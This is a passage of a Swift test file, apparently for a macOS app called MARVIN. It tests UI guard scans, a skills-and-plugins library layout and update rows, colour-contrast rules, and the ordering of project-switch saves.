        let hits = PaneSourceScan.smallTextViolations(in: paneStdSources, allowlist: PaneSourceScan.migrating)
        runner.expect(hits.isEmpty, "text under 11 pt: \(hits.joined(separator: "; "))")
        runner.expect(!PaneSourceScan.smallTextViolations(in: ["Fake.swift": "Text(\"x\").font(.system(size: 9.5))"], allowlist: [:]).isEmpty, "9.5 pt text is caught")
        runner.expect(!PaneSourceScan.smallTextViolations(in: ["Fake.swift": "Text(\"x\").font(.caption2)"], allowlist: [:]).isEmpty, "caption2 (10 pt) is caught")
        runner.expect(!PaneSourceScan.smallTextViolations(in: ["Fake.swift": "Text(\"x\").font(.caption.monospaced())"], allowlist: [:]).isEmpty, "caption is 10 pt on macOS")
        runner.expect(PaneSourceScan.smallTextViolations(in: ["Fake.swift": "Image(systemName: \"chevron.right\")\n    .font(.system(size: 8, weight: .semibold))"], allowlist: [:]).isEmpty, "a glyph is not text")
        runner.expect(PaneSourceScan.smallTextViolations(in: ["Fake.swift": "Text(\"x\").font(.system(size: 11))"], allowlist: [:]).isEmpty, "11 pt is the floor, not a violation")
    }

    runner.test("guard: no fixed-height band under a pane's list") {
        // The owner, 25.11: a fixed 200 pt History under an empty pane. A literal `.frame(height: N)` of
        // 100 pt or more is a band that cannot grow and cannot shrink; it needs `// fixed: <why>` on the
        // line or one of the two above it, or it goes through `PaneBandPlan`.
        let hits = PaneSourceScan.fixedHeightViolations(in: heightGuardSources)
        runner.expect(hits.isEmpty, "fixed-height bands: \(hits.joined(separator: "; "))")
        runner.expect(!PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "GitGraphView(cwd: p)\n    .frame(height: 200)"]).isEmpty, "a 200 pt band is caught")
        runner.expect(!PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "ScrollView { x }\n    .frame(maxWidth: .infinity, height: 120.0)"]).isEmpty, "with other arguments too")
        runner.expect(PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "Color.clear.frame(width: 12, height: 12)"]).isEmpty, "a 12 pt glyph box is not a band")
        runner.expect(PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "x.frame(minHeight: 140, maxHeight: .infinity)"]).isEmpty, "a floor is not a fixed band")
        runner.expect(PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "// fixed: a text editor, the sheet sizes to it\nTextEditor(text: $t)\n    .frame(height: 160)"]).isEmpty, "a justified one passes")
        runner.expect(PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "TextEditor(text: $t)\n    .font(.body)\n    .frame(height: 160)"]).isEmpty, "a text editor is a field, not a band")
        runner.expect(PaneSourceScan.fixedHeightViolations(in: ["Fake.swift": "// .frame(height: 300)"]).isEmpty, "a comment is not code")
        runner.expect(heightGuardSources["SourceControlChangesView.swift"] != nil, "the Source Control list is under the guard")
        runner.expect(heightGuardSources["LeftPane.swift"] != nil, "the Files pane's tools band is under the guard")
    }

    runner.test("guard: the migrated panes are not on the allowlist") {
        for done in ["SkillsPane.swift", "PluginsPane.swift", "PracticePane.swift"] {
            runner.expect(PaneSourceScan.migrating[done] == nil, "\(done) is on the standard")
        }
        for (file, owner) in PaneSourceScan.migrating {
            runner.expect(!owner.isEmpty, "\(file) names who is migrating it")
        }
    }
}

// MARK: - Skills and Plugins: one library layout (`MARVINLogic/LibraryPlan.swift`)

private func libraryEntry(_ id: String, _ name: String? = nil, on: Bool? = true, group: String = "g", summary: String = "",
                          publisher: String = "", keywords: [String] = [], blocked: Bool? = nil,
                          update: LibraryUpdate = .none) -> LibraryEntry {
    LibraryEntry(id: id, name: name ?? id, summary: summary, publisher: publisher, keywords: keywords,
                 place: on.map { .installed(on: $0) } ?? .offered(group: group),
                 issue: blocked.map { LibraryIssue(blocked: $0, reason: "why") }, update: update)
}

runner.suite("library: Skills and Plugins") {
    let waiting = LibraryUpdate.waiting(from: "1.0.0", to: "1.1.0")
    let entries = [
        libraryEntry("z", "zeta"), libraryEntry("a", "Alpha"),
        libraryEntry("u", "upd", on: false, update: waiting), libraryEntry("w", "wait", update: waiting),
        libraryEntry("o", "off", on: false), libraryEntry("b", "broken", blocked: true, update: waiting),
        libraryEntry("f", "failed", update: .failed("gone")), libraryEntry("d", "done", update: .done),
        libraryEntry("n", "named-wrong", blocked: false),
        libraryEntry("c1", "cat", on: nil, group: "one"), libraryEntry("c2", "bird", on: nil, group: "two"),
    ]
    let offers = [LibraryGroup(key: "two", title: "Two"), LibraryGroup(key: "one", title: "One"),
                  LibraryGroup(key: "none", title: "None"), LibraryGroup(key: "ask", title: "Ask", keepWhenEmpty: true)]

    runner.test("Installed: what is wrong first, then on, then off; an update does not move a row") {
        let s = LibraryPlan.sections(.installed, entries, offers: offers)
        runner.expect(s.map(\.key), equals: ["attention", "enabled", "available"], "three groups")
        runner.expect(s[0].ids, equals: ["b", "f"], "not loaded, then the failed update")
        runner.expect(s[1].ids, equals: ["a", "d", "n", "w", "z"], "on, by name whatever its case; a warning and a waiting update stay here")
        runner.expect(s[2].ids, equals: ["o", "u"], "off")
        runner.expect(s[1].title, equals: "On in this project", "title")
        runner.expect(LibraryPlan.sections(.installed, []).isEmpty, "nothing installed draws no headers")
    }

    runner.test("a long Off group starts closed, a short one open") {
        func off(_ n: Int) -> [LibraryEntry] { (0..<n).map { libraryEntry("\($0)", on: false) } }
        runner.expect(LibraryPlan.sections(.installed, off(12)).first?.startsCollapsed == false, "12 are shown")
        runner.expect(LibraryPlan.sections(.installed, off(13)).first?.startsCollapsed == true, "13 are folded")
        runner.expect(LibraryPlan.sections(.installed, (0..<200).map { libraryEntry("\($0)") }).first?.startsCollapsed == false, "what is on is never folded")
    }

    runner.test("Updates: what waits, what went wrong, what is done; offers never") {
        let s = LibraryPlan.sections(.updates, entries, offers: offers)
        runner.expect(s.map(\.key), equals: ["waiting", "failed", "done"], "groups")
        runner.expect(s.map(\.ids), equals: [["b", "u", "w"], ["f"], ["d"]], "rows")
        runner.expect(LibraryPlan.waitingCount(entries), equals: 3, "the tab's number is the rows that wait")
    }

    runner.test("Updates: a source to confirm and a source that is silent have groups of their own") {
        let rows = [
            LibraryEntry(id: "p", name: "proposed", summary: "", place: .installed(on: false), proposed: true),
            LibraryEntry(id: "s", name: "silent", summary: "", place: .installed(on: true), update: .silent("The source did not answer.")),
            libraryEntry("w", "wait", update: waiting),
        ]
        let s = LibraryPlan.sections(.updates, rows)
        runner.expect(s.map(\.key), equals: ["waiting", "proposed", "silent"], "groups")
        runner.expect(s.last?.startsCollapsed == true, "no answer is quiet: closed")
        runner.expect(LibraryMark.of(rows[1]) == nil, "and it puts no mark on the row")
        runner.expect(LibraryPlan.sections(.installed, rows).map(\.key), equals: ["enabled", "available"], "nor under Needs attention")
        runner.expect(LibraryPlan.waitingCount(rows), equals: 1, "only what waits is counted")
    }

    runner.test("Browse: groups in the pane's order; an empty one only when it carries an action") {
        let s = LibraryPlan.sections(.browse, entries, offers: offers)
        runner.expect(s.map(\.key), equals: ["two", "one", "ask"], "order, and `none` is not drawn")
        runner.expect(s.map(\.ids), equals: [["c2"], ["c1"], []], "rows")
    }

    runner.test("a filter in Browse ranks one list: name first, then publisher, then prose") {
        let offered = [
            libraryEntry("prose", "alpha", on: nil, group: "one", summary: "Finds sec issues"),
            libraryEntry("inside", "my-sec", on: nil, group: "two"),
            libraryEntry("start", "security-pack", on: nil, group: "two"),
            libraryEntry("maker", "zulu", on: nil, group: "one", publisher: "SecCorp"),
            libraryEntry("tag", "beta", on: nil, group: "one", keywords: ["security"]),
            libraryEntry("no", "other", on: nil, group: "one"),
        ]
        let s = LibraryPlan.sections(.browse, offered, offers: offers, filter: "sec")
        runner.expect(s.map(\.key), equals: ["matches"], "one list across marketplaces")
        runner.expect(s[0].ids, equals: ["start", "inside", "maker", "prose", "tag"], "ranked, then by name")
        runner.expect(LibraryPlan.sections(.browse, offered, offers: offers, filter: "zzz").isEmpty, "no match is no group")
    }

    runner.test("a filter looks at one tab and says where else it found something") {
        let hits = LibraryPlan.matchesElsewhere(.installed, entries, filter: "a")
        runner.expect(hits.map(\.tab), equals: [.browse], "Browse has a match")
        runner.expect(hits.map(\.count), equals: [1], "one: cat")
        runner.expect(LibraryPlan.matchesElsewhere(.browse, entries, filter: "bird").isEmpty, "nothing installed is called bird")
        runner.expect(LibraryPlan.matchesElsewhere(.installed, entries, filter: "  ").isEmpty, "no filter, no hint")
        runner.expect(LibraryPlan.matchesElsewhere(.updates, entries, filter: "off").map(\.tab), equals: [.installed], "from Updates to Installed")
    }

    runner.test("a tab shows its number only when there is one") {
        runner.expect(LibraryPlan.tabTitle(.updates, browse: "Browse", waiting: 8), equals: "Updates 8", "eight")
        runner.expect(LibraryPlan.tabTitle(.updates, browse: "Browse", waiting: 0), equals: "Updates", "quiet at zero")
        runner.expect(LibraryPlan.tabTitle(.browse, browse: "Suggested", waiting: 8), equals: "Suggested", "the pane's own word")
    }

    runner.test("an empty Updates tab says which kind of empty it is") {
        runner.expect(LibraryPlan.updatesIdle(installed: 0, checkable: 0, checked: false), equals: .nothingInstalled, "none")
        runner.expect(LibraryPlan.updatesIdle(installed: 4, checkable: 0, checked: true), equals: .nothingToCheck, "no sources")
        runner.expect(LibraryPlan.updatesIdle(installed: 4, checkable: 3, checked: false), equals: .notChecked(3), "never asked is not up to date")
        runner.expect(LibraryPlan.updatesIdle(installed: 4, checkable: 3, checked: true), equals: .upToDate(3), "asked")
    }

    runner.test("a row's mark is its most urgent state, told by shape and words") {
        runner.expect(LibraryMark.of(entries[5]), equals: .notLoaded, "not loaded beats a waiting update")
        runner.expect(LibraryMark.of(entries[6]), equals: .updateFailed, "failed")
        runner.expect(LibraryMark.of(entries[8]), equals: .advice, "loaded, with a warning")
        runner.expect(LibraryMark.of(entries[3]), equals: .updateWaiting, "waiting")
        runner.expect(LibraryMark.of(entries[0]) == nil, "most rows have none")
        let all: [LibraryMark] = [.notLoaded, .updateFailed, .advice, .updateWaiting]
        runner.expect(Set(all.map(\.symbol)).count, equals: 4, "four shapes")
        runner.expect(Set(all.map(\.words)).count, equals: 4, "four words")
    }

    runner.test("a waiting update says from and to, and never an invented version") {
        runner.expect(waiting.line(fetched: nil), equals: "1.0.0 \u{2192} 1.1.0", "versions")
        runner.expect(LibraryUpdate.waiting(from: "1", to: "1").line(fetched: "2026-10-02T12:40:55Z"), equals: "Your copy is from 2 Oct 2026", "the same number twice says nothing")
        runner.expect(LibraryUpdate.waiting(from: nil, to: nil).sentence(fetched: "2026-10-02T12:40:55Z"), equals: "Update available. Your copy is from 2 Oct 2026.", "one plain sentence")
        runner.expect(waiting.sentence(fetched: nil), equals: "Update available. Your copy is 1.0.0, the newest is 1.1.0.", "with versions")
        runner.expect(LibraryUpdate.waiting(from: nil, to: nil).line(fetched: nil), equals: "A newer version is upstream", "no date either")
        runner.expect(LibraryUpdate.done.line(fetched: "2026-10-02T12:40:55Z") == nil, "only while it waits")
    }

    runner.test("a problem is a sentence") {
        let issue = LibraryIssue(blocked: true, reason: "frontmatter has no `description:` \u{2014} the loader skips it.")
        runner.expect(issue.reason, equals: "Frontmatter has no description \u{2014} the loader skips it.", "capital, no backticks")
        runner.expect(issue.cause, equals: "Frontmatter has no description", "a row says the cause only")
    }

    runner.test("the detail sits beside the list from 640 points, and neither grows without end") {
        runner.expect(LibraryLayout.listWidth(in: 260) == nil, "260: one column")
        runner.expect(LibraryLayout.listWidth(in: 639) == nil, "639: one column")
        runner.expect(LibraryLayout.listWidth(in: 640), equals: 280, "640: the narrowest list")
        runner.expect(LibraryLayout.listWidth(in: 900), equals: 360, "in between")
        runner.expect(LibraryLayout.listWidth(in: 1240), equals: 400, "1240: the widest list")
        runner.expect(LibraryLayout.listWidth(in: 2560), equals: 400, "and no wider")
        runner.expect(LibraryLayout.splitFrom - LibraryLayout.listMinimum >= 320, "the detail has room at the narrowest split")
    }

    runner.test("beside the list a selected row shows its detail; alone it opens on request") {
        var p = LibraryPlace()
        runner.expect(p.shown(in: ["a", "b"], split: true) == nil, "wide, nothing selected: the overview")
        p.selection = "b"
        runner.expect(p.shown(in: ["a", "b"], split: true), equals: "b", "wide: an arrow key is enough")
        runner.expect(p.shown(in: ["a", "b"], split: false) == nil, "narrow: it is not")
        p.open("b")
        runner.expect(p.shown(in: ["a", "b"], split: false), equals: "b", "a click is")
        runner.expect(p.shown(in: ["a"], split: true) == nil, "a row that left takes its detail along")
        runner.expect(p.shown(in: ["a"], split: false) == nil, "and gives the list back")
        p.back()
        runner.expect(p.selection, equals: "b", "Back keeps the row selected")
        runner.expect(!p.detailOpen, "and closes the detail")
    }

    runner.test("the overview counts the rows of the list's own groups") {
        let o = LibraryOverview(entries)
        runner.expect(o.installed, equals: 9, "installed")
        runner.expect(o.attention, equals: 2, "attention")
        runner.expect(o.firstAttention, equals: "b", "what its line opens")
        runner.expect(o.on, equals: 5, "on")
        runner.expect(o.off, equals: 2, "off")
        runner.expect(o.on + o.off + o.attention, equals: o.installed, "every entry once")
        runner.expect(o.waiting, equals: 3, "waiting")
        runner.expect(LibraryOverview([]).firstAttention == nil, "nothing installed")
    }

    runner.test("white reads at 4.5:1 on any accent colour") {
        // The system's accents (blue, purple, pink, red, orange, yellow, green, graphite) and white.
        let accents: [(Double, Double, Double)] = [
            (0, 0.44, 1), (0.04, 0.52, 1), (0.69, 0.32, 0.87), (1, 0.18, 0.33), (1, 0.27, 0.23), (1, 0.58, 0),
            (1, 0.84, 0.04), (0.2, 0.78, 0.35), (0.56, 0.56, 0.58), (1, 1, 1),
        ]
        for a in accents {
            let c = AccentFill.forWhiteText(red: a.0, green: a.1, blue: a.2)
            runner.expect(AccentFill.contrastOnWhite(c.red, c.green, c.blue) >= 4.5, "\(a)")
        }
        let dark = AccentFill.forWhiteText(red: 0, green: 0.2, blue: 0.5)
        runner.expect(dark.blue, equals: 0.5, "a colour that is dark enough stays as it is")
    }

    runner.test("a chip's words read at 4.5:1 on its own wash, whatever its colour") {
        // The default accent, the other system accents, and the colours an outcome chip carries.
        let colours = ["007AFF", "0091FF", "DB34F2", "FF375F", "FF4245", "FF9230", "FFD600", "30D158", "98989D"]
            + [UIPalette.success, UIPalette.warning, UIPalette.danger, UIPalette.plan].flatMap { [$0.dark, $0.light] }
            + [GitStatusPalette.addedDark, GitStatusPalette.addedLight, GitStatusPalette.deletedDark, GitStatusPalette.deletedLight]
            // The tool badge, and the build task's brown, grey and cyan.
            + ["4FC9DD", "0B6B7D", "6AAEFF", "0A4FB8", "A3A1F9", "4338B8", "CB94F4", "7B2FB0", "AC7F5E", "B78A66", "8E8E93", "00C0E8", "3CD3FE"]
        for hex in colours {
            for dark in [true, false] {
                let words = AccentFill.onWash(hex, dark: dark)
                for (name, surface) in UIPalette.surfaces {
                    for wash in [AccentFill.washAtRest, AccentFill.washHovered] {
                        let under = AccentFill.washed(hex, over: dark ? surface.dark : surface.light, wash)
                        let ratio = ContrastRatio.ratio(words, under)
                        runner.expect(ratio >= 4.5, "\(hex) as \(words) on \(name), \(dark ? "dark" : "light"), \(wash): \(String(format: "%.2f", ratio))")
                    }
                }
                for (name, surface) in UIPalette.surfaces {
                    runner.expect(ContrastRatio.ratio(words, dark ? surface.dark : surface.light) >= 4.5, "\(hex) on \(name) without a wash")
                }
            }
        }
        runner.expect(AccentFill.onWash("FFD600", dark: true), equals: "FFD600", "a colour that reads stays as it is")
        runner.expect(abs(ContrastRatio.hue(AccentFill.onWash("007AFF", dark: true)) - ContrastRatio.hue("007AFF")) < 4, "blue stays blue")
    }

    runner.test("a badge on a wash of its own colour takes the words' colour for it") {
        let app = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path + "/MARVIN/"
        for (file, tint) in [("SheetKit", "tint"), ("PaneSectionHeader", "tint"), ("PaneDisclosureHeader", "tint"), ("LeftPane", "badgeTint"), ("GitGraphView", "tint"),
                             ("ChatMessageRow", "style.tint"), ("BuildTaskSheet", "kindColor(task.kind)")] {
            let source = (try? String(contentsOfFile: app + file + ".swift", encoding: .utf8)) ?? ""
            runner.expect(source.contains(".foregroundStyle(MarvinTheme.onWash(\(tint)))"), "\(file)")
        }
    }

    runner.test("only a symbol takes the raw accent, words take the accent for words") {
        let app = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path + "/MARVIN"
        let files = ((try? FileManager.default.contentsOfDirectory(atPath: app)) ?? []).filter { $0.hasSuffix(".swift") && !$0.hasPrefix("SurfaceSnapshot") }
        runner.expect(files.count > 100, "the app's files are there")
        for file in files {
            let lines = ((try? String(contentsOfFile: app + "/" + file, encoding: .utf8)) ?? "").components(separatedBy: "\n")
            for (n, line) in lines.enumerated() where line.contains("accentColor") || line.contains("controlAccentColor") {
                guard line.contains("foregroundStyle("), !line.contains("onWash(") else {
                    runner.expect(!line.contains(".foregroundColor"), "\(file):\(n + 1) \(line)")
                    continue
                }
                let above = lines[max(0, n - 3)...n].joined()
                runner.expect(above.contains("Image(systemName") && !above.contains("Text("), "\(file):\(n + 1) \(line)")
            }
        }
        // Functions that give a colour to words.
        for (file, line) in [("SessionsPane", "case .finished: return MarvinTheme.accentText"), ("ChatMessageRow", "case .user: MarvinTheme.accentText"),
                             ("ChatModeToolbar", "case \"xhigh\", \"max\": return MarvinTheme.accentText"), ("ChatModeToolbar", "default: return MarvinTheme.accentText"),
                             ("AppStatusBar", "? MarvinTheme.accentText : nil")] {
            let source = (try? String(contentsOfFile: app + "/" + file + ".swift", encoding: .utf8)) ?? ""
            runner.expect(source.contains(line), "\(file): \(line)")
        }
    }

    runner.test("the id of a project comes from the engine's list, no screen works it out") {
        let app = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().path + "/MARVIN"
        for file in ((try? FileManager.default.contentsOfDirectory(atPath: app)) ?? []) where file.hasSuffix(".swift") {
            let source = (try? String(contentsOfFile: app + "/" + file, encoding: .utf8)) ?? ""
            runner.expect(!source.contains("ProjectIdSlug"), file)
        }
        let pane = (try? String(contentsOfFile: app + "/PracticePane.swift", encoding: .utf8)) ?? ""
        runner.expect(pane.contains("private var projectId: String? { bridge.activeProjectId }"), "Practice asks for the project that is open")
        runner.expect(pane.contains("reason: loadError"), "and says why it could not load")
    }

    runner.test("each tab keeps its own row, and what was just added is brought into view") {
        var p = LibraryPlace(selection: "a", detailOpen: true)
        p.go(to: .browse)
        runner.expect(p.selection == nil && !p.detailOpen, "a new tab starts at its list")
        p.open("c1")
        p.filter = "cat"
        p.go(to: .installed)
        runner.expect(p.selection, equals: "a", "the first tab's row is still there")
        runner.expect(p.filter, equals: "cat", "a filter goes along")
        p.reveal("new", in: .installed)
        runner.expect(p.filter, equals: "", "a filter must not hide the new one")
        runner.expect(p.shown(in: ["new"], split: false), equals: "new", "open")
    }

    runner.test("a day is written out") {
        var utc = Calendar(identifier: .gregorian); utc.timeZone = TimeZone(identifier: "UTC")!
        runner.expect(FriendlyDate.day("2026-10-02T17:40:55Z", calendar: utc), equals: "2 Oct 2026", "date")
        runner.expect(FriendlyDate.day("soon", calendar: utc), equals: "soon", "not a date")
    }

    // The project a list, a switch or an update belongs to (LibrarySync).

    /// A sync that has read `project` with these switches on.
    func librarySync(_ project: String, on: Set<String>) -> LibrarySync {
        var s = LibrarySync()
        let read = s.startRead(of: project)
        _ = s.finishRead(read, enabled: on, open: project)
        return s
    }

    runner.test("a late answer of the project before does not replace the open one's list") {
        var s = LibrarySync()
        let atlas = s.startRead(of: "/w/atlas")
        let harbor = s.startRead(of: "/w/harbor")
        runner.expect(s.finishRead(harbor, enabled: ["b"], open: "/w/harbor"), equals: true, "the open project's answer")
        runner.expect(s.finishRead(atlas, enabled: ["a"], open: "/w/harbor"), equals: false, "the late one is dropped")
        runner.expect(s.readFor, equals: "/w/harbor", "read for")
        runner.expect(s.isOn("a", in: "/w/harbor"), equals: false, "the first project's switch")
        runner.expect(s.isOn("b", in: "/w/harbor"), equals: true, "the open project's switch")
        runner.expect(s.isCurrent(atlas, open: "/w/harbor"), equals: false, "a late failure is not shown either")
    }

    runner.test("nor is it shown while the open project has not answered yet") {
        var s = librarySync("/w/harbor", on: ["b"])
        let atlas = s.startRead(of: "/w/atlas")
        runner.expect(s.isCurrent(atlas, open: "/w/harbor"), equals: false, "a late failure")
        runner.expect(s.finishRead(atlas, enabled: ["a"], open: "/w/harbor"), equals: false, "a late answer")
        runner.expect(s.shows("/w/harbor"), equals: true, "the list on screen stays")
    }

    runner.test("nor does an earlier answer of the same project replace a later one") {
        var s = LibrarySync()
        let first = s.startRead(of: "/w/atlas"), second = s.startRead(of: "/w/atlas")
        runner.expect(s.finishRead(second, enabled: ["new"], open: "/w/atlas"), equals: true, "the later answer")
        runner.expect(s.finishRead(first, enabled: ["old"], open: "/w/atlas"), equals: false, "the earlier answer")
        runner.expect(s.isOn("new", in: "/w/atlas"), equals: true, "the later state")
    }

    runner.test("asking for a project's list is not having read it: no switch moves before") {
        var s = librarySync("/w/atlas", on: ["a"])
        _ = s.startRead(of: "/w/harbor")
        runner.expect(s.readFor, equals: "/w/atlas", "still the list of the one before")
        runner.expect(s.shows("/w/harbor"), equals: false, "not the open project's")
        runner.expect(s.turn("b", on: true, open: "/w/harbor"), equals: false, "the switch is refused")
        runner.expect(s.nextWrite(in: "/w/harbor"), equals: nil, "nothing to save there")
        runner.expect(s.nextWrite(in: "/w/atlas"), equals: nil, "nor in the one before")
        runner.expect(LibrarySync().shows(nil), equals: false, "no project")
    }

    runner.test("two quick switches are saved one after another and both stay") {
        var s = librarySync("/w/atlas", on: ["a"])
        runner.expect(s.turn("b", on: true, open: "/w/atlas"), equals: true, "the first switch")
        let first = s.nextWrite(in: "/w/atlas")
        runner.expect(first?.enabled, equals: ["a", "b"], "the first save")
        runner.expect(s.turn("c", on: true, open: "/w/atlas"), equals: true, "the second switch")
        // Both show at once; the second waits for the first.
        runner.expect(s.isOn("b", in: "/w/atlas") && s.isOn("c", in: "/w/atlas"), equals: true, "both show at once")
        runner.expect(s.nextWrite(in: "/w/atlas"), equals: nil, "the second waits")
        s.finishWrite(first!, saved: true)
        let second = s.nextWrite(in: "/w/atlas")
        runner.expect(second?.enabled, equals: ["a", "b", "c"], "the second save has both")
        s.finishWrite(second!, saved: true)
        runner.expect(s.nextWrite(in: "/w/atlas"), equals: nil, "nothing left")
        runner.expect(s.isOn("a", in: "/w/atlas") && s.isOn("b", in: "/w/atlas") && s.isOn("c", in: "/w/atlas"), equals: true, "all three on")
    }

    runner.test("on and off again in one go ends off") {
        var s = librarySync("/w/atlas", on: [])
        _ = s.turn("b", on: true, open: "/w/atlas")
        _ = s.turn("b", on: false, open: "/w/atlas")
        runner.expect(s.isOn("b", in: "/w/atlas"), equals: false, "shows off")
        var sent: [[String]] = []
        while let w = s.nextWrite(in: "/w/atlas") { sent.append(w.enabled); s.finishWrite(w, saved: true) }
        runner.expect(sent, equals: [["b"], []], "two saves in order")
        runner.expect(s.isOn("b", in: "/w/atlas"), equals: false, "ends off")
    }

    runner.test("a refused switch goes back, and the next one is saved without it") {
        var s = librarySync("/w/atlas", on: ["a"])
        _ = s.turn("b", on: true, open: "/w/atlas")
        _ = s.turn("a", on: false, open: "/w/atlas")
        let first = s.nextWrite(in: "/w/atlas")!
        s.finishWrite(first, saved: false)
        runner.expect(s.isOn("b", in: "/w/atlas"), equals: false, "goes back")
        let second = s.nextWrite(in: "/w/atlas")!
        runner.expect(second.enabled, equals: [], "saved without it")
        s.finishWrite(second, saved: false)
        runner.expect(s.isOn("a", in: "/w/atlas"), equals: true, "goes back too")
    }

    runner.test("a list read before a save does not undo the save") {
        var s = librarySync("/w/atlas", on: ["a"])
        let read = s.startRead(of: "/w/atlas")
        _ = s.turn("b", on: true, open: "/w/atlas")
        let write = s.nextWrite(in: "/w/atlas")!
        s.finishWrite(write, saved: true)
        runner.expect(s.finishRead(read, enabled: ["a"], open: "/w/atlas"), equals: true, "the answer is taken")
        runner.expect(s.isOn("b", in: "/w/atlas"), equals: true, "the save holds")
        // One asked for afterwards is believed.
        let later = s.startRead(of: "/w/atlas")
        _ = s.finishRead(later, enabled: ["a"], open: "/w/atlas")
        runner.expect(s.isOn("b", in: "/w/atlas"), equals: false, "a later list is believed")
    }

    runner.test("switches still waiting when another project opens go to their own") {
        var s = librarySync("/w/atlas", on: ["a"])
        _ = s.turn("b", on: true, open: "/w/atlas")
        _ = s.turn("c", on: true, open: "/w/atlas")
        let first = s.nextWrite(in: "/w/atlas")!
        let read = s.startRead(of: "/w/harbor")
        runner.expect(s.finishRead(read, enabled: ["x"], open: "/w/harbor"), equals: true, "the new list")
        s.finishWrite(first, saved: true)
        let second = s.nextWrite(in: "/w/atlas")
        runner.expect(second?.project, equals: "/w/atlas", "the save's own project")
        runner.expect(second?.enabled, equals: ["a", "b", "c"], "its own list")
        _ = s.turn("y", on: true, open: "/w/harbor")
        runner.expect(s.nextWrite(in: "/w/harbor")?.enabled, equals: ["x", "y"], "the new project's save")
        runner.expect(LibrarySync.elsewhere("/w/atlas", open: "/w/harbor"), equals: " in atlas", "named")
        runner.expect(LibrarySync.elsewhere("/w/atlas", open: "/w/atlas"), equals: "", "not named while open")
    }

    runner.test("guard: the panes store and switch through LibrarySync") {
        for file in ["SkillsPane.swift", "PluginsPane.swift"] {
            let src = paneStdSources[file] ?? ""
            for call in ["sync.startRead(of:", "guard sync.finishRead(read", "guard sync.turn(", "sync.nextWrite(in: open)", "sync.finishWrite(write", "sync.shows(bridge.projectWorkDir)"] {
                runner.expect(src.contains(call), equals: true, "\(file): \(call)")
            }
            // The list on screen is stored in one place, behind that guard.
            let stores = src.components(separatedBy: file == "SkillsPane.swift" ? "index = parsed" : "plugins = answer.plugins").count - 1
            runner.expect(stores, equals: 1, "one place")
            runner.expect(src.contains("plugins = parsed.plugins"), equals: false, "not past the guard")
        }
    }

    runner.test("guard: both panes draw through the one layout") {
        for file in ["SkillsPane.swift", "PluginsPane.swift"] {
            let src = paneStdSources[file] ?? ""
            runner.expect(src.contains("PaneLibrary(words:"), "\(file) uses PaneLibrary")
            for own in ["PaneListRow(", "PaneScrollList(", "PaneHeader(", "PaneGroup("] {
                runner.expect(!src.contains(own), "\(file) draws no list of its own: \(own)")
            }
        }
    }
}

// MARK: - Newer versions of skills and plugins (`MARVINLogic/LibraryUpdates.swift`, ADR-0154)

runner.suite("library: updates") {
    let wire = #"""
    {"look":true,"checkedAt":"2026-12-20T08:00:00.000Z","triedAt":null,"checking":false,"count":2,"items":[
      {"id":"skill:notes","kind":"skill","scope":"user-global","name":"notes","folder":"notes","state":"update","reason":null,"quiet":false,
       "source":{"label":"https://example.com/a/skills","url":"https://example.com/a/skills"},"proposal":null,
       "from":{"commit":"3f2a91c0ffee"},"to":{"version":"2.0.0","commit":"9b8d7c6e5f4a","date":"2026-12-19T08:00:00Z"},
       "tree":"tree:2","attention":["script","address","script"],"files":3,"local":"clean","auto":true,"hold":false,"checkedAt":"x","kept":[]},
      {"id":"project:notes","kind":"skill","scope":"project-local","name":"notes","folder":"notes","state":"current","quiet":true,
       "source":{"label":"s","url":null},"proposal":null,"from":{},"to":null,"tree":null,"attention":[],"files":0,"local":"changed","auto":false,"hold":false,
       "kept":[{"id":"k","at":"2026-12-01T08:00:00Z","version":{"version":"1.0.0"}}]},
      {"id":"plugin:kit@market","kind":"plugin","name":"kit","state":"update","source":{"label":"kit in the marketplace market","url":null},
       "from":{"version":"1.0.0"},"to":{"version":"1.1.0"},"tree":"tree:3","local":"clean"},
      {"id":"skill:mine","kind":"skill","name":"mine","state":"yours","from":{},"proposal":{"from":"git","label":"https://example.com/a/mine","same":false}},
      {"id":"skill:odd","kind":"skill","name":"odd","state":"a word of tomorrow","from":{},"local":"another"}
    ]}
    """#
    let state = try? JSONDecoder().decode(LibraryState.self, from: Data(wire.utf8))

    runner.test("the engine's list is read, and an unknown word is not good news") {
        runner.expect(state?.items.count, equals: 5, "five rows")
        runner.expect(state?.row("skill:notes")?.to?.name, equals: "2.0.0", "to")
        runner.expect(state?.row("skill:notes")?.from.name, equals: "3f2a91c", "a commit when there is no version")
        runner.expect(state?.row("skill:odd")?.state, equals: .unchecked, "not up to date")
        runner.expect(state?.row("skill:odd")?.local, equals: .unknown, "not clean")
        runner.expect(state?.row("project:notes")?.kept.first?.version.name, equals: "1.0.0", "a kept version")
    }

    runner.test("the rail counts what waits, per kind") {
        runner.expect(state?.waiting("skill"), equals: 1, "skills")
        runner.expect(state?.waiting("plugin"), equals: 1, "plugins")
        runner.expect(state?.checkable("skill"), equals: 2, "with a source")
        runner.expect(state?.proposed("skill").map(\.id), equals: ["skill:mine"], "to confirm")
    }

    runner.test("a row says what moves and what deserves a look") {
        let notes = state?.row("skill:notes")
        runner.expect(notes?.line(fetched: nil), equals: "3f2a91c \u{2192} 2.0.0 \u{00B7} scripts, new addresses", "each kind once")
        runner.expect(notes?.wantsALook, equals: true, "not with Update All")
        runner.expect(state?.row("plugin:kit@market")?.wantsALook, equals: false, "this one can go")
        runner.expect(state?.row("project:notes")?.wantsALook, equals: true, "changed here")
        runner.expect(state?.row("project:notes")?.isProjects, equals: true, "the project's own")
        runner.expect(state?.row("skill:mine")?.proposalSentence, equals: "Looks like it comes from example.com/a/mine.", "a proposal, not a fact")
        runner.expect(LibraryRow(id: "a", name: "a", state: .yours).standing, equals: "Yours, no source", "left in peace")
        runner.expect(LibraryRow(id: "a", name: "a", state: .current, autoAt: "2026-12-19T12:00:00Z").byItself?.hasPrefix("Updated by itself on 19 Dec 2026") == true, "not silent")
        runner.expect(LibraryRow(id: "a", name: "a", state: .current).byItself == nil, "nor invented")
        runner.expect(LibraryRow(id: "a", name: "a", state: .offline).update, equals: .silent("The source did not answer."), "quiet, not a failure")
